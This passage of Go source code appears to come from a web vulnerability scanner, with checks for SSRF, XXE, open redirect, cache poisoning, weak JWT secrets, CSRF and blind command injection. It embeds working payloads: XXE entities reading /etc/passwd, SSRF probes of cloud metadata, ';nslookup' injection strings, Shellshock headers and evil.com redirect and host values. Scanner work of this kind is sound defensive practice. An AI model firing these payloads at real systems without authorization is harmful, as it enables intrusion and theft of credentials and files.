			// Reflected arbitrary origin + credentials: full cross-origin auth bypass in browsers.
			severity = SeverityHigh
			description = "CORS misconfiguration: arbitrary origin reflected back with credentials=true. Any malicious site can make credentialed cross-origin requests and read authenticated responses."
		} else {
			// Wildcard without credentials: public resources only, no auth risk.
			severity = SeverityMedium
			description = "CORS misconfiguration: arbitrary origin accepted (no credentials). Cross-origin reads of non-credentialed responses are possible."
		}
		return []Finding{withRaw(resp, string(body), Finding{
			CheckName:   "cors-misconfiguration",
			Severity:    severity,
			URL:         target,
			Payload:     "Origin: https://evil.com",
			Evidence:    fmt.Sprintf("ACAO: %s, ACAC: %s", acao, acac),
			Description: description,
		})}
	}
	return nil
}

// --- Information Disclosure ---

func (s *Scanner) checkInfoDisclosure(target string, client *http.Client) []Finding {
	u, err := url.Parse(target)
	if err != nil {
		return nil
	}
	base := fmt.Sprintf("%s://%s", u.Scheme, u.Host)

	sensitivePaths := []struct {
		path    string
		pattern string
		desc    string
	}{
		{"/.env", "DB_PASSWORD", "Environment configuration file exposed"},
		{"/.git/config", "[core]", "Git repository configuration exposed"},
		{"/server-status", "Apache Server Status", "Apache server-status page exposed"},
		{"/.DS_Store", "\x00\x00\x00\x01Bud1", "macOS .DS_Store file exposed"},
		{"/web.config", "<configuration>", "IIS web.config file exposed"},
		{"/robots.txt", "Disallow", "robots.txt found (informational)"},
		{"/.well-known/security.txt", "Contact", "security.txt found (informational)"},
	}

	var findings []Finding
	for _, sp := range sensitivePaths {
		testURL := base + sp.path
		body, resp, err := doGet(client, testURL)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && strings.Contains(body, sp.pattern) {
			severity := SeverityMedium
			if sp.path == "/robots.txt" || sp.path == "/.well-known/security.txt" {
				severity = SeverityInfo
			}
			if sp.path == "/.env" || sp.path == "/.git/config" {
				severity = SeverityHigh
			}
			findings = append(findings, Finding{
				CheckName:   "info-disclosure",
				Severity:    severity,
				URL:         testURL,
				Evidence:    sp.desc,
				RawResponse: formatResponse(resp, body),
				Description: fmt.Sprintf("Sensitive file accessible: %s", sp.path),
			})
		}
	}
	return findings
}

// --- Helpers ---

func doGet(client *http.Client, url string) (string, *http.Response, error) {
	resp, err := client.Get(url)
	if err != nil {
		return "", nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20)) // 1MB limit
	return string(body), resp, err
}

func (s *Scanner) doGetNoFollow(targetURL string) (string, *http.Response, error) {
	resp, err := s.noFollowClient.Get(targetURL)
	if err != nil {
		return "", nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return string(body), resp, err
}

func injectParam(targetURL, param, value string) string {
	u, err := url.Parse(targetURL)
	if err != nil {
		return targetURL + "?" + param + "=" + url.QueryEscape(value)
	}
	q := u.Query()
	q.Set(param, value)
	u.RawQuery = q.Encode()
	return u.String()
}

func truncate(s string, maxLen int) string {
	if len(s) <= maxLen {
		return s
	}
	return s[:maxLen] + "..."
}

// formatResponse builds a raw HTTP response string from response object and body.
func formatResponse(resp *http.Response, body string) string {
	if resp == nil {
		return ""
	}

	var buf strings.Builder
	buf.WriteString(resp.Proto + " " + resp.Status + "\r\n")
	for hk, hvals := range resp.Header {
		for _, hv := range hvals {
			buf.WriteString(hk + ": " + hv + "\r\n")
		}
	}
	buf.WriteString("\r\n")
	if len(body) > 10000 {
		buf.WriteString(body[:10000])
		buf.WriteString("\n... (truncated)")
	} else {
		buf.WriteString(body)
	}
	return buf.String()
}

// formatRequest builds a raw HTTP request string from a request object (the one
// that produced a response — resp.Request). Recovers the body via GetBody, which
// http.NewRequest sets for string/byte bodies.
func formatRequest(req *http.Request) string {
	if req == nil {
		return ""
	}
	var buf strings.Builder
	buf.WriteString(req.Method + " " + req.URL.RequestURI() + " " + req.Proto + "\r\n")
	host := req.Host
	if host == "" {
		host = req.URL.Host
	}
	buf.WriteString("Host: " + host + "\r\n")
	for hk, hvals := range req.Header {
		for _, hv := range hvals {
			buf.WriteString(hk + ": " + hv + "\r\n")
		}
	}
	buf.WriteString("\r\n")
	if req.GetBody != nil {
		if rc, err := req.GetBody(); err == nil {
			b, _ := io.ReadAll(io.LimitReader(rc, 1<<20))
			rc.Close()
			buf.Write(b)
		}
	}
	return buf.String()
}

// withRaw populates RawRequest/RawResponse on a finding from the response that
// triggered it (when not already set), so the UI shows the real HTTP exchange
// instead of only the evidence string.
func withRaw(resp *http.Response, body string, f Finding) Finding {
	if resp != nil {
		if f.RawRequest == "" {
			f.RawRequest = formatRequest(resp.Request)
		}
		if f.RawResponse == "" {
			f.RawResponse = formatResponse(resp, body)
		}
	}
	return f
}

// injectBodyParam produces an application/x-www-form-urlencoded body with the target param set to payload.
func injectBodyParam(params map[string]string, targetParam, payload string) string {
	vals := url.Values{}
	if params != nil {
		for k, v := range params {
			vals.Set(k, v)
		}
	}
	vals.Set(targetParam, payload)
	return vals.Encode()
}

func doPost(client *http.Client, targetURL, contentType, body string) (string, *http.Response, error) {
	req, err := http.NewRequest("POST", targetURL, strings.NewReader(body))
	if err != nil {
		return "", nil, err
	}
	req.Header.Set("Content-Type", contentType)
	resp, err := client.Do(req)
	if err != nil {
		return "", nil, err
	}
	defer resp.Body.Close()
	respBody, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return string(respBody), resp, err
}

// injectedRequest is a request produced by injectPayload with metadata about
// the injection vector.
type injectedRequest struct {
	Request     *http.Request
	ContentType string // "query", "form", "json"
	Param       string
}

// injectPayload creates multiple HTTP requests that inject payload into param
// across different content types: query string (GET), form-encoded (POST), and
// JSON (POST). Callers can iterate the returned slice to cover all vectors.
func injectPayload(targetURL, param, payload string) []injectedRequest {
	var reqs []injectedRequest

	// 1. Query-string injection (GET)
	qURL := injectParam(targetURL, param, payload)
	if req, err := http.NewRequest("GET", qURL, nil); err == nil {
		reqs = append(reqs, injectedRequest{Request: req, ContentType: "query", Param: param})
	}

	// 2. Form-encoded injection (POST)
	formBody := injectBodyParam(nil, param, payload)
	if req, err := http.NewRequest("POST", targetURL, strings.NewReader(formBody)); err == nil {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		reqs = append(reqs, injectedRequest{Request: req, ContentType: "form", Param: param + " (POST body)"})
	}

	// 3. JSON injection (POST)
	jsonObj := map[string]string{param: payload}
	if jsonBytes, err := json.Marshal(jsonObj); err == nil {
		if req, err := http.NewRequest("POST", targetURL, bytes.NewReader(jsonBytes)); err == nil {
			req.Header.Set("Content-Type", "application/json")
			reqs = append(reqs, injectedRequest{Request: req, ContentType: "json", Param: param + " (JSON body)"})
		}
	}

	return reqs
}

// doInjectedRequest executes an injectedRequest and returns the response body.
func doInjectedRequest(client *http.Client, ir injectedRequest) (string, *http.Response, error) {
	resp, err := client.Do(ir.Request)
	if err != nil {
		return "", nil, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return string(body), resp, err
}

// paramDiscoveryRe matches common API parameter names in response bodies
// such as "param_name": or param_name= patterns.
var paramDiscoveryRe = regexp.MustCompile(`(?:["'](\w{2,30})["']\s*:|[?&](\w{2,30})=)`)

// inputNameRe matches <input ... name="paramName" ...> in HTML.
var inputNameRe = regexp.MustCompile(`(?i)<input[^>]+name\s*=\s*["']([^"']+)["']`)

// selectNameRe matches <select ... name="paramName" ...> in HTML.
var selectNameRe = regexp.MustCompile(`(?i)<select[^>]+name\s*=\s*["']([^"']+)["']`)

// textareaNameRe matches <textarea ... name="paramName" ...> in HTML.
var textareaNameRe = regexp.MustCompile(`(?i)<textarea[^>]+name\s*=\s*["']([^"']+)["']`)

// discoverParams fetches the target URL and extracts parameter names from
// HTML form inputs, URL query strings, and common API-style patterns in the
// response body. Returns a deduplicated list of parameter names.
func (s *Scanner) discoverParams(targetURL string, client *http.Client) []string {
	seen := make(map[string]bool)

	// Extract from the URL query string itself.
	if u, err := url.Parse(targetURL); err == nil {
		for k := range u.Query() {
			seen[k] = true
		}
	}

	// Fetch the page and mine for parameters.
	body, _, err := doGet(client, targetURL)
	if err != nil || len(body) == 0 {
		return mapKeys(seen)
	}

	// HTML form inputs: <input name="...">, <select name="...">, <textarea name="...">
	for _, re := range []*regexp.Regexp{inputNameRe, selectNameRe, textareaNameRe} {
		for _, m := range re.FindAllStringSubmatch(body, -1) {
			if len(m) > 1 && m[1] != "" {
				seen[m[1]] = true
			}
		}
	}

	// API-style JSON keys and query parameters found in the body.
	for _, m := range paramDiscoveryRe.FindAllStringSubmatch(body, 100) {
		for _, g := range m[1:] {
			if g != "" {
				seen[g] = true
			}
		}
	}

	return mapKeys(seen)
}

// mapKeys returns the keys of a map as a sorted slice.
func mapKeys(m map[string]bool) []string {
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	return keys
}

func (s *Scanner) checkSSRF(target string, client *http.Client) []Finding {
	ssrfPayloads := []string{
		"http://127.0.0.1/",
		"http://169.254.169.254/latest/meta-data/",
		"http://[::1]/",
		"http://0x7f000001/",
	}
	params := paramsOr(target, "url", "uri", "path", "data", "ref", "site")
	baseline, _, _ := doGet(client, target)

	for _, param := range params {
		for _, payload := range ssrfPayloads {
			testURL := injectParam(target, param, payload)
			body, resp, err := doGet(client, testURL)
			if err == nil {
				if ind := ssrfIndicator(body, baseline, payload); ind != "" {
					return []Finding{withRaw(resp, body, Finding{
						CheckName:   "ssrf",
						Severity:    SeverityHigh,
						URL:         testURL,
						Parameter:   param,
						Payload:     payload,
						Evidence:    "Internal data indicator found: " + ind,
						Description: "Server-Side Request Forgery: application fetches attacker-supplied URL revealing internal resources",
					})}
				}
			}
		}
	}
	postParam := "url"
	for _, payload := range ssrfPayloads {
		postBody := injectBodyParam(nil, postParam, payload)
		body, resp, err := doPost(client, target, "application/x-www-form-urlencoded", postBody)
		if err == nil {
			if ind := ssrfIndicator(body, baseline, payload); ind != "" {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "ssrf",
					Severity:    SeverityHigh,
					URL:         target,
					Parameter:   postParam + " (POST body)",
					Payload:     payload,
					Evidence:    "Internal data indicator found: " + ind,
					Description: "Server-Side Request Forgery via POST: application fetches attacker-supplied URL revealing internal resources",
				})}
			}
		}
	}
	return nil
}

// ssrfIndicator returns the internal-data marker found in body, or "". The
// payload is removed first and markers already on the unmodified page are
// ignored, so an application that merely echoes the URL back is not reported.
func ssrfIndicator(body, baseline, payload string) string {
	body = strings.ReplaceAll(body, payload, "")
	for _, ind := range []string{"ami-id", "instance-id", "root:x:0:0", "iam/security-credentials"} {
		if strings.Contains(body, ind) && !strings.Contains(baseline, ind) {
			return ind
		}
	}
	return ""
}

func (s *Scanner) checkXXE(target string, client *http.Client) []Finding {
	type xxePayload struct {
		body      string
		indicator string
	}
	payloads := []xxePayload{
		{
			body:      `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
			indicator: "root:",
		},
		{
			body:      `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>`,
			indicator: "",
		},
	}

	for _, p := range payloads {
		body, resp, err := doPost(client, target, "application/xml", p.body)
		if err != nil {
			continue
		}
		if strings.Contains(body, "root:") && strings.Contains(body, "/bin/") {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "xxe",
				Severity:    SeverityCritical,
				URL:         target,
				Payload:     truncate(p.body, 100),
				Evidence:    "File /etc/passwd content found in response",
				Description: "XML External Entity injection: external entity resolved exposing local file contents",
			})}
		}
		if p.indicator != "" && strings.Contains(body, p.indicator) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "xxe",
				Severity:    SeverityCritical,
				URL:         target,
				Payload:     truncate(p.body, 100),
				Evidence:    "File content indicator: " + p.indicator,
				Description: "XML External Entity injection: external entity resolved exposing local file contents",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkHostHeaderInjection(target string, client *http.Client) []Finding {
	evilHost := "evil.attacker.com"
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Host = evilHost
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	bodyStr := string(body)

	location := resp.Header.Get("Location")
	if strings.Contains(bodyStr, evilHost) || strings.Contains(location, evilHost) {
		evidence := "Host reflected in response body"
		if strings.Contains(location, evilHost) {
			evidence = "Host reflected in Location header: " + location
		}
		return []Finding{withRaw(resp, bodyStr, Finding{
			CheckName:   "host-header-injection",
			Severity:    SeverityMedium,
			URL:         target,
			Payload:     "Host: " + evilHost,
			Evidence:    evidence,
			Description: "Host header injection: modified Host header value reflected in response enabling cache poisoning or password reset attacks",
		})}
	}
	return nil
}

// dangerousRedirect reports whether a Location header sends the browser to a
// script URI or to the test's foreign host. A payload merely echoed in the
// page body is not a redirect.
func dangerousRedirect(location string) bool {
	l := strings.ToLower(strings.TrimSpace(location))
	if strings.HasPrefix(l, "javascript:") || strings.HasPrefix(l, "data:") {
		return true
	}
	// "//evil.com", "/\\evil.com" and "https://evil.com" all leave the site.
	if i := strings.Index(l, "://"); i >= 0 {
		l = l[i+3:]
	}
	return strings.HasPrefix(strings.TrimLeft(l, "/\\"), "evil.com")
}

func (s *Scanner) checkOpenRedirectAdvanced(target string, client *http.Client) []Finding {
	type redirectPayload struct {
		payload string
		desc    string
	}
	payloads := []redirectPayload{
		{"javascript:alert(1)", "javascript: URI scheme"},
		{"data:text/html,<script>alert(1)</script>", "data: URI scheme"},
		{"//evil.com/%2f..", "protocol-relative URL with path bypass"},
		{"/\\evil.com", "backslash redirect bypass"},
	}
	params := paramsOr(target, "url", "redirect", "next", "return", "goto")

	for _, param := range params {
		for _, p := range payloads {
			testURL := injectParam(target, param, p.payload)
			body, resp, err := s.doGetNoFollow(testURL)
			if err != nil || resp == nil {
				continue
			}
			location := resp.Header.Get("Location")
			if dangerousRedirect(location) {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "redirect-advanced",
					Severity:    SeverityMedium,
					URL:         testURL,
					Parameter:   param,
					Payload:     p.payload,
					Evidence:    "Redirect via " + p.desc + " — Location: " + location,
					Description: "Advanced open redirect: application redirects using dangerous URI schemes or encoding bypass",
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkHTTPMethodOverride(target string, client *http.Client) []Finding {
	postWith := func(header string) (int, string, *http.Response, error) {
		req, err := http.NewRequest("POST", target, strings.NewReader(""))
		if err != nil {
			return 0, "", nil, err
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		if header != "" {
			req.Header.Set(header, "DELETE")
		}
		resp, err := client.Do(req)
		if err != nil {
			return 0, "", nil, err
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		return resp.StatusCode, string(body), resp, nil
	}

	// Compare against the same POST without an override header: only a
	// difference the header causes is evidence. An error status (405, 501)
	// means the override was refused, not honoured.
	plainStatus, plainBody, _, err := postWith("")
	if err != nil {
		return nil
	}
	plainDeleted := strings.Contains(strings.ToLower(plainBody), "deleted")

	for _, header := range []string{"X-HTTP-Method-Override", "X-Method-Override", "X-HTTP-Method"} {
		status, body, resp, err := postWith(header)
		if err != nil || status >= 400 {
			continue
		}
		deleted := strings.Contains(strings.ToLower(body), "deleted") && !plainDeleted
		if status != plainStatus || deleted {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "http-method-override",
				Severity:    SeverityMedium,
				URL:         target,
				Payload:     header + ": DELETE",
				Evidence:    fmt.Sprintf("Response status %d with override (same POST without it: %d)", status, plainStatus),
				Description: "HTTP method override accepted: server processes method override headers enabling potential access control bypass",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkSecurityMisconfig(target string, client *http.Client) []Finding {
	u, err := url.Parse(target)
	if err != nil {
		return nil
	}
	base := fmt.Sprintf("%s://%s", u.Scheme, u.Host)

	type misconfigPath struct {
		path     string
		pattern  string
		desc     string
		severity Severity
	}
	paths := []misconfigPath{
		{"/.htaccess", "RewriteRule", "Apache .htaccess file exposed", SeverityMedium},
		{"/phpinfo.php", "phpinfo()", "PHP info page exposed", SeverityMedium},
		{"/debug", "Traceback", "Debug endpoint with stack trace exposed", SeverityHigh},
		{"/elmah.axd", "Error Log", "ELMAH error log exposed", SeverityHigh},
		{"/server-info", "Server Version", "Apache server-info exposed", SeverityMedium},
		{"/actuator", "beans", "Spring Boot Actuator exposed", SeverityHigh},
		{"/actuator/env", "activeProfiles", "Spring Boot Actuator env exposed", SeverityCritical},
	}

	var findings []Finding
	for _, mc := range paths {
		testURL := base + mc.path
		body, resp, err := doGet(client, testURL)
		if err != nil || resp == nil {
			continue
		}
		if resp.StatusCode == 200 && strings.Contains(body, mc.pattern) {
			findings = append(findings, withRaw(resp, body, Finding{
				CheckName:   "security-misconfig",
				Severity:    mc.severity,
				URL:         testURL,
				Evidence:    mc.desc,
				Description: fmt.Sprintf("Security misconfiguration: %s at %s", mc.desc, mc.path),
			}))
		}
	}
	return findings
}

func (s *Scanner) checkCSRFTokenMissing(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil || resp == nil {
		return nil
	}

	ct := resp.Header.Get("Content-Type")
	if !strings.Contains(ct, "text/html") {
		return nil
	}

	if !strings.Contains(body, "<form") {
		return nil
	}

	csrfNames := []string{
		"csrf", "csrftoken", "csrf_token", "csrf-token",
		"_token", "authenticity_token", "__RequestVerificationToken",
		"antiforgery", "anti-forgery", "xsrf", "xsrf-token",
	}

	lowerBody := strings.ToLower(body)
	for _, name := range csrfNames {
		if strings.Contains(lowerBody, name) {
			return nil
		}
	}

	poc := GenerateCSRFPoC(target, "POST", map[string]string{"param": "value"})
	return []Finding{withRaw(resp, body, Finding{
		CheckName:   "csrf-missing",
		Severity:    SeverityMedium,
		URL:         target,
		Evidence:    "HTML form found without CSRF token",
		Description: "Missing CSRF token: form lacks anti-CSRF token making it vulnerable to cross-site request forgery",
		PoC:         poc,
		Remediation: "Add a unique, unpredictable CSRF token to every state-changing form. " +
			"Validate the token server-side on submission. Use SameSite=Strict or Lax on session cookies.",
	})}
}

func (s *Scanner) checkCachePoisoning(target string, client *http.Client) []Finding {
	type poisonHeader struct {
		header string
		value  string
	}
	headers := []poisonHeader{
		{"X-Forwarded-Host", "evil-cache.com"},
		{"X-Forwarded-Scheme", "nothttps"},
		{"X-Forwarded-Proto", "nothttps"},
		{"X-Original-URL", "/admin"},
		{"X-Rewrite-URL", "/admin"},
	}

	for _, ph := range headers {
		req, err := http.NewRequest("GET", target, nil)
		if err != nil {
			continue
		}
		req.Header.Set(ph.header, ph.value)
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		bodyStr := string(body)

		if strings.Contains(bodyStr, ph.value) || strings.Contains(resp.Header.Get("Location"), ph.value) {
			return []Finding{withRaw(resp, bodyStr, Finding{
				CheckName:   "cache-poisoning",
				Severity:    SeverityMedium,
				URL:         target,
				Payload:     ph.header + ": " + ph.value,
				Evidence:    "Header value reflected in response",
				Description: "Web cache poisoning: injected header value reflected in response, potentially poisoning cached pages",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkJWTWeakness(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil || resp == nil {
		return nil
	}

	sources := []string{body}
	for _, cookie := range resp.Cookies() {
		sources = append(sources, cookie.Value)
	}
	if auth := resp.Header.Get("Authorization"); auth != "" {
		sources = append(sources, auth)
	}

	for _, src := range sources {
		tokens := extractJWTs(src)
		for _, token := range tokens {
			parts := strings.SplitN(token, ".", 3)
			if len(parts) != 3 {
				continue
			}

			headerBytes, err := base64.RawURLEncoding.DecodeString(parts[0])
			if err != nil {
				continue
			}

			var header map[string]interface{}
			if err := json.Unmarshal(headerBytes, &header); err != nil {
				continue
			}

			alg, ok := header["alg"]
			if !ok {
				continue
			}
			algStr := fmt.Sprintf("%v", alg)
			algLower := strings.ToLower(algStr)

			if algLower == "none" {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "jwt-weakness",
					Severity:    SeverityCritical,
					URL:         target,
					Evidence:    "JWT with alg:" + algStr + " found",
					Description: "JWT algorithm none vulnerability: token uses no signature verification allowing forgery",
				})}
			}
			if algStr == "HS256" {
				// Attempt verification with common weak secrets.
				weakSecrets := []string{"secret", "password", "key", "jwt_secret", "token", "changeme", "123456", "admin", "test", "default"}
				signingInput := parts[0] + "." + parts[1]
				sigBytes, sigErr := base64.RawURLEncoding.DecodeString(parts[2])
				foundSecret := ""
				if sigErr == nil {
					for _, ws := range weakSecrets {
						mac := hmac.New(sha256.New, []byte(ws))
						mac.Write([]byte(signingInput))
						if hmac.Equal(mac.Sum(nil), sigBytes) {
							foundSecret = ws
							break
						}
					}
				}
				if foundSecret != "" {
					return []Finding{withRaw(resp, body, Finding{
						CheckName:   "jwt-weakness",
						Severity:    SeverityCritical,
						Confidence:  ConfidenceHigh,
						URL:         target,
						Payload:     foundSecret,
						Evidence:    fmt.Sprintf("JWT with alg:HS256 signed with weak secret %q — verified via HMAC-SHA256", foundSecret),
						Description: "JWT signed with a known weak secret. An attacker can forge arbitrary tokens to impersonate any user.",
					})}
				}
				// No weak secret matched — informational only.
				return []Finding{withRaw(resp, body, Finding{
					CheckName:  "jwt-weakness",
					Severity:   SeverityInfo,
					Confidence: ConfidenceLow,
					URL:        target,
					Evidence:   "JWT with alg:" + algStr + " found; common weak secrets not confirmed",
					Description: "JWT uses symmetric HMAC algorithm (HS256). No common weak secret was confirmed, " +
						"but the token may still be vulnerable to brute-force with a larger dictionary.",
				})}
			}
		}
	}
	return nil
}

func extractJWTs(s string) []string {
	var tokens []string
	words := strings.FieldsFunc(s, func(r rune) bool {
		return r == ' ' || r == '"' || r == '\'' || r == ',' || r == ';' ||
			r == '\n' || r == '\r' || r == '\t' || r == '{' || r == '}'
	})
	for _, w := range words {
		if !strings.HasPrefix(w, "eyJ") {
			continue
		}
		if strings.Count(w, ".") != 2 {
			continue
		}
		parts := strings.SplitN(w, ".", 3)
		if len(parts) == 3 && len(parts[0]) > 3 && len(parts[1]) > 3 {
			tokens = append(tokens, w)
		}
	}
	return tokens
}

func (s *Scanner) checkIDOR(target string, client *http.Client) []Finding {
	params := paramsOr(target, "id", "user_id", "account", "uid", "profile")

	for _, param := range params {
		url1 := injectParam(target, param, "1")
		url2 := injectParam(target, param, "2")

		body1, resp1, err := doGet(client, url1)
		if err != nil || resp1 == nil || resp1.StatusCode != 200 {
			continue
		}
		body2, resp2, err := doGet(client, url2)
		if err != nil || resp2 == nil || resp2.StatusCode != 200 {
			continue
		}

		if body1 != body2 && len(body1) > 50 && len(body2) > 50 {
			return []Finding{withRaw(resp1, body1, Finding{
				CheckName:  "idor",
				Severity:   SeverityInfo,
				Confidence: ConfidenceLow,
				URL:        url1,
				Parameter:  param,
				Payload:    "1 and 2",
				Evidence:   fmt.Sprintf("Both IDs return 200 with different content (%d vs %d bytes)", len(body1), len(body2)),
				Description: "Potential IDOR -- verify with authenticated sessions. Sequential numeric IDs return " +
					"different data, but actual authorization bypass requires testing with distinct user sessions. " +
					"This is informational until authenticated scanning confirms actual access control failure.",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkRateLimit(target string, client *http.Client) []Finding {
	totalRequests := 100
	var lastStatus int
	rateLimited := false

	for i := 0; i < totalRequests; i++ {
		_, resp, err := doGet(client, target)
		if err != nil {
			continue
		}
		lastStatus = resp.StatusCode
		if resp.StatusCode == 429 {
			rateLimited = true
			break
		}
		if resp.Header.Get("X-RateLimit-Remaining") == "0" || resp.Header.Get("Retry-After") != "" {
			rateLimited = true
			break
		}
	}

	if !rateLimited && lastStatus == 200 {
		return []Finding{{
			CheckName:   "rate-limit-missing",
			Severity:    SeverityLow,
			URL:         target,
			Payload:     fmt.Sprintf("%d rapid sequential requests", totalRequests),
			Evidence:    fmt.Sprintf("All %d requests succeeded (status: %d) with no rate limiting", totalRequests, lastStatus),
			Description: "No rate limiting detected: endpoint allows unlimited rapid requests enabling brute-force attacks",
		}}
	}
	return nil
}

// --- Security Headers (Passive) ---

func (s *Scanner) checkSecurityHeaders(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil || resp == nil {
		return nil
	}

	rawResponse := formatResponse(resp, body)
	var findings []Finding

	headerChecks := []struct {
		header   string
		severity Severity
		desc     string
	}{
		{"Strict-Transport-Security", SeverityLow, "Missing HSTS header: transport layer not enforced via Strict-Transport-Security"},
		{"Content-Security-Policy", SeverityLow, "Missing CSP header: no Content-Security-Policy to mitigate XSS and injection attacks"},
		{"X-Content-Type-Options", SeverityLow, "Missing X-Content-Type-Options header: browser MIME-sniffing not prevented"},
		{"X-Frame-Options", SeverityLow, "Missing X-Frame-Options header: page may be framed enabling clickjacking"},
		{"Referrer-Policy", SeverityLow, "Missing Referrer-Policy header: referrer information may leak to third parties"},
		{"Permissions-Policy", SeverityInfo, "Missing Permissions-Policy header: browser features not restricted"},
	}

	for _, hc := range headerChecks {
		if resp.Header.Get(hc.header) == "" {
			findings = append(findings, withRaw(resp, body, Finding{
				CheckName:   "security-headers",
				Severity:    hc.severity,
				URL:         target,
				Evidence:    "Header missing: " + hc.header,
				RawResponse: rawResponse,
				Description: hc.desc,
			}))
		}
	}

	if server := resp.Header.Get("Server"); server != "" {
		for _, v := range []string{"/", ".", "0", "1", "2", "3", "4", "5", "6", "7", "8", "9"} {
			if strings.Contains(server, v) {
				findings = append(findings, Finding{
					CheckName:   "security-headers",
					Severity:    SeverityInfo,
					URL:         target,
					Evidence:    "Server: " + server,
					RawResponse: rawResponse,
					Description: "Server header leaks version information enabling targeted attacks",
				})
				break
			}
		}
	}

	if xpb := resp.Header.Get("X-Powered-By"); xpb != "" {
		findings = append(findings, Finding{
			CheckName:   "security-headers",
			Severity:    SeverityInfo,
			URL:         target,
			Evidence:    "X-Powered-By: " + xpb,
			RawResponse: rawResponse,
			Description: "X-Powered-By header present: technology stack information disclosed",
		})
	}

	return findings
}

// --- OOB Blind Checks ---

func (s *Scanner) checkBlindSSRF(target string, client *http.Client) []Finding {
	params := paramsOr(target, "url", "redirect", "callback")
	for _, param := range params {
		oobURL := s.oobInject("http", Finding{
			CheckName:   "blind-ssrf",
			Severity:    SeverityCritical,
			URL:         target,
			Description: "Blind SSRF confirmed via out-of-band interaction: server made external request to attacker-controlled host",
		})
		if oobURL == "" {
			return nil
		}
		testURL := injectParam(target, param, oobURL)
		doGet(client, testURL)
	}
	return nil // findings produced by post-scan OOB resolution
}

func (s *Scanner) checkBlindXSS(target string, client *http.Client) []Finding {
	oobURL := s.oobInject("http", Finding{
		CheckName:   "blind-xss",
		Severity:    SeverityCritical,
		URL:         target,
		Description: "Blind XSS confirmed via out-of-band interaction: injected script/image tag triggered callback",
	})
	if oobURL == "" {
		return nil
	}
	xssPayloads := []string{
		fmt.Sprintf(`<script src="%s"></script>`, oobURL),
		fmt.Sprintf(`<img src="%s">`, oobURL),
	}
	params := paramsOr(target, "name", "comment", "feedback")
	for _, param := range params {
		for _, payload := range xssPayloads {
			postBody := injectBodyParam(nil, param, payload)
			doPost(client, target, "application/x-www-form-urlencoded", postBody)
		}
	}
	return nil
}

func (s *Scanner) checkBlindXXE(target string, client *http.Client) []Finding {
	oobDomain := s.oobInject("dns", Finding{
		CheckName:   "blind-xxe",
		Severity:    SeverityCritical,
		URL:         target,
		Payload:     "XXE with OOB DNS entity",
		Description: "Blind XXE confirmed via out-of-band interaction: XML entity resolved causing DNS/HTTP callback",
	})
	if oobDomain == "" {
		return nil
	}
	xxePayload := fmt.Sprintf(`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://%s">]><root>&xxe;</root>`, oobDomain)
	doPost(client, target, "application/xml", xxePayload)
	return nil
}

func (s *Scanner) checkBlindCmdI(target string, client *http.Client) []Finding {
	return forParams(target, []string{"cmd"}, func(param string) []Finding {
		return s.checkBlindCmdIParam(target, client, param)
	})
}

func (s *Scanner) checkBlindCmdIParam(target string, client *http.Client, param string) []Finding {
	oobDomain := s.oobInject("dns", Finding{
		CheckName:   "blind-cmdi",
		Severity:    SeverityCritical,
		URL:         target,
		Description: "Blind command injection confirmed via out-of-band interaction: DNS lookup triggered by injected command",
	})
	if oobDomain == "" {
		return nil
	}
	payloads := []string{
		fmt.Sprintf(";nslookup %s;", oobDomain),
		fmt.Sprintf("|nslookup %s", oobDomain),
		fmt.Sprintf("`nslookup %s`", oobDomain),
	}
	for _, payload := range payloads {
		testURL := injectParam(target, param, payload)
		doGet(client, testURL)
	}
	return nil
}

// --- Timing-based Code Execution ---

func (s *Scanner) checkShellshock(target string, client *http.Client) []Finding {
	payload := "() { :;}; sleep 5"
	headers := []string{"User-Agent", "Cookie", "Referer"}

	baseStart := time.Now()
	doGet(client, target)
	baseline := time.Since(baseStart)

	for _, header := range headers {
		req, err := http.NewRequest("GET", target, nil)
		if err != nil {
			continue
		}
		req.Header.Set(header, payload)
		start := time.Now()
		resp, err := client.Do(req)
		elapsed := time.Since(start)
		if err != nil {
			continue
		}
		resp.Body.Close()

		if elapsed > 4500*time.Millisecond && elapsed > baseline+3*time.Second {
			req2, _ := http.NewRequest("GET", target, nil)
			req2.Header.Set(header, "() { :;}; sleep 10")
			start2 := time.Now()
			resp2, err2 := client.Do(req2)
			elapsed2 := time.Since(start2)
			if err2 == nil {
				resp2.Body.Close()
			}
			if err2 == nil && elapsed2 > 9*time.Second {
				return []Finding{{
					CheckName:   "shellshock",
